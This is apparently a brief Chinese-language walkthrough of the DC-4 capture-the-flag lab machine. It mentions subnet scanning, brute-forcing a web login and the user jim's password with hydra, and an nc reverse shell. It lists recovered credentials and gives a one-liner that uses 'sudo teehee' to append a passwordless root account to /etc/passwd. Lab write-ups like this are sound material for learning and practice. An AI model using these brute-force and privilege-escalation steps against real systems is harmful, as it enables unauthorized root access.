# DC4靶场

信息收集

扫描ip网段得IP `192.168.164.160`

爆破得账户密码`admin happy`

`du -h`统计文件大小

`df -h`磁盘挂载情况

nc反弹shell

hydra爆破jim密码，注意要用cat，因为隐藏了很多密码

**手动添加账户**

`/etc/passwd`

投影

`/etc/shadow`

添加组

jim

jibril04

^xHhA&hvim0y

准备提权，使用sudo -l查看是否有能够执行root权限的命令

teehee是一个文件编辑命令，能够以root写入文件

```
echo "test::0:0:::/bin/bash" |sudo teehee -a /etc/passwd
```

![](../../assets/1784620814539-c105993e-ed5a-4ba9-8bc-6a682a4b.png)
